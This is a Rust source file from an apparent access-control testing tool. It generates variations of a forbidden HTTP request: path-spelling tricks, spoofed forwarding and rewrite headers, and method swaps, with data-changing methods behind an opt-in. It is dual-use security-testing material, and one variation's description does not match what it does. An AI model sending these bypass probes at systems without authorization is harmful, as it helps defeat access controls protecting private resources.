//! The catalogue of variations tried against a forbidden request.
//!
//! Each [`Variation`] is a small, published, non-destructive change: it
//! spells the path differently, adds a header a front-end proxy might trust,
//! or swaps the method. The point is to find out whether the access control
//! on a path is enforced everywhere or only by a rule that matches the exact
//! request a browser sends.

use alloc::format;
use alloc::string::{String, ToString};
use alloc::vec::Vec;

use crate::{Options, Request, is_safe_method, pct, with_query};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Category {
    /// A different spelling of the request-line path.
    Path,
    /// An extra request header.
    Header,
    /// A different HTTP method.
    Method,
}

impl Category {
    pub fn label(self) -> &'static str {
        match self {
            Category::Path => "path",
            Category::Header => "header",
            Category::Method => "method",
        }
    }
}

/// One variation of the request.
#[derive(Debug, Clone)]
pub struct Variation {
    pub id: String,
    pub category: Category,
    pub label: String,
    pub detail: String,
    pub method: String,
    /// The request-line target to send.
    pub target: String,
    /// Extra headers to add (replacing any of the same name).
    pub headers: Vec<(String, String)>,
}

/// Build the variations for `req`. Duplicates and any variation that is
/// exactly the original request are dropped, so each one actually differs.
pub fn variations(req: &Request, opts: &Options) -> Vec<Variation> {
    let method = req.method().to_string();
    let target = req.target().to_string();
    let path = req.path().to_string();
    let query = req.query().to_string();
    let base_url = req.base_url().unwrap_or_default();

    let mut out: Vec<Variation> = Vec::new();
    let mut push = |id: &str,
                    category: Category,
                    label: &str,
                    detail: &str,
                    m: &str,
                    t: String,
                    headers: Vec<(String, String)>| {
        // Drop one that equals the original request in every way we vary.
        if m == method && t == target && headers.is_empty() {
            return;
        }
        if out
            .iter()
            .any(|v| v.method == m && v.target == t && v.headers == headers)
        {
            return;
        }
        out.push(Variation {
            id: id.to_string(),
            category,
            label: label.to_string(),
            detail: detail.to_string(),
            method: m.to_string(),
            target: t,
            headers,
        });
    };

    // ---- path spellings ----------------------------------------------------
    let p = &path;
    let path_variants: &[(&str, &str, String)] = &[
        ("slash-suffix", "trailing slash", format!("{p}/")),
        ("dot-slash-suffix", "append /.", format!("{p}/.")),
        ("double-slash-suffix", "append //", format!("{p}//")),
        ("dot-segment-prefix", "prefix /./", format!("/.{p}")),
        ("semicolon-dotdot", "append /..;/", format!("{p}/..;/")),
        ("semicolon-suffix", "append ;/", format!("{p};/")),
        ("encoded-slash-suffix", "append %2f", format!("{p}%2f")),
        ("space-suffix", "append %20", format!("{p}%20")),
        ("tab-suffix", "append %09", format!("{p}%09")),
        ("dot-suffix", "append /.", format!("{p}.")),
        ("json-suffix", "append .json", format!("{p}.json")),
        ("double-slash-prefix", "leading //", format!("/{p}")),
    ];
    for (id, detail, new_path) in path_variants {
        push(
            id,
            Category::Path,
            "path spelling",
            detail,
            &method,
            with_query(new_path, &query),
            Vec::new(),
        );
    }

    // Case of the last path segment, and encoding its first byte.
    let cut = p.rfind('/').map_or(0, |i| i + 1);
    let (prefix, last) = p.split_at(cut);
    if !last.is_empty() {
        push(
            "uppercase",
            Category::Path,
            "path spelling",
            "upper-case path",
            &method,
            with_query(&p.to_uppercase(), &query),
            Vec::new(),
        );
        let mut cap = String::from(prefix);
        let mut chars = last.chars();
        if let Some(c) = chars.next() {
            cap.extend(c.to_uppercase());
            cap.push_str(chars.as_str());
        }
        push(
            "capitalize",
            Category::Path,
            "path spelling",
            "capitalise last segment",
            &method,
            with_query(&cap, &query),
            Vec::new(),
        );
        let first = last.as_bytes()[0];
        let encoded = format!("{prefix}{}{}", pct(first), &last[1..]);
        push(
            "encode-first-byte",
            Category::Path,
            "path spelling",
            "percent-encode the first byte of the last segment",
            &method,
            with_query(&encoded, &query),
            Vec::new(),
        );
    }

    // A trailing query/fragment marker, only when there is no query already.
    if query.is_empty() {
        for (id, detail, suffix) in [
            ("question-suffix", "append ?", "?"),
            ("hash-suffix", "append #", "#"),
        ] {
            push(
                id,
                Category::Path,
                "path spelling",
                detail,
                &method,
                format!("{p}{suffix}"),
                Vec::new(),
            );
        }
    }

    // ---- headers -----------------------------------------------------------
    // Rewrite headers: ask for the root and name the real path in a header a
    // front-end may route on.
    for (id, name) in [
        ("x-original-url", "X-Original-URL"),
        ("x-rewrite-url", "X-Rewrite-URL"),
    ] {
        push(
            id,
            Category::Header,
            "rewrite header",
            "request / and name the path in a rewrite header",
            &method,
            with_query("/", &query),
            [(name.to_string(), target.clone())].into(),
        );
    }

    // Forwarding and client-address headers a reverse proxy might trust.
    let ip = opts.ip.as_str();
    let spoof: &[(&str, &str, &str)] = &[
        ("x-forwarded-for", "X-Forwarded-For", ip),
        ("x-forwarded-host", "X-Forwarded-Host", ip),
        ("x-forwarded-host-local", "X-Forwarded-Host", "localhost"),
        ("x-forwarded-server", "X-Forwarded-Server", "localhost"),
        ("x-host", "X-Host", ip),
        ("x-custom-ip-authorization", "X-Custom-IP-Authorization", ip),
        ("x-originating-ip", "X-Originating-IP", ip),
        ("x-remote-ip", "X-Remote-IP", ip),
        ("x-remote-addr", "X-Remote-Addr", ip),
        ("x-client-ip", "X-Client-IP", ip),
        ("x-real-ip", "X-Real-IP", ip),
        ("true-client-ip", "True-Client-IP", ip),
        ("cluster-client-ip", "Cluster-Client-IP", ip),
        ("x-proxyuser-ip", "X-ProxyUser-IP", ip),
    ];
    for (id, name, value) in spoof {
        push(
            id,
            Category::Header,
            "forwarding header",
            "add a header a front-end proxy might trust",
            &method,
            target.clone(),
            [(name.to_string(), value.to_string())].into(),
        );
    }
    if !base_url.is_empty() {
        push(
            "referer-self",
            Category::Header,
            "forwarding header",
            "set Referer to the site's own URL",
            &method,
            target.clone(),
            [("Referer".to_string(), base_url.clone())].into(),
        );
    }

    // ---- methods -----------------------------------------------------------
    // Read-only method swaps are always tried; the rest only on opt-in.
    let mut methods: Vec<(&str, bool)> =
        [("GET", false), ("HEAD", false), ("OPTIONS", false)].into();
    if opts.include_unsafe {
        for m in ["POST", "PUT", "PATCH", "DELETE", "TRACE"] {
            methods.push((m, true));
        }
    }
    for (m, is_unsafe) in methods {
        // The read-only set stays read-only; skip a swap the opt-in didn't
        // allow, and skip swapping to the method it already is.
        if is_unsafe && !opts.include_unsafe {
            continue;
        }
        if !is_unsafe && !is_safe_method(m) {
            continue;
        }
        let detail = if is_unsafe {
            "change the method (may change data on the target)"
        } else {
            "change the method"
        };
        push(
            &format!("method-{}", m.to_ascii_lowercase()),
            Category::Method,
            "method",
            detail,
            m,
            target.clone(),
            Vec::new(),
        );
    }

    out
}
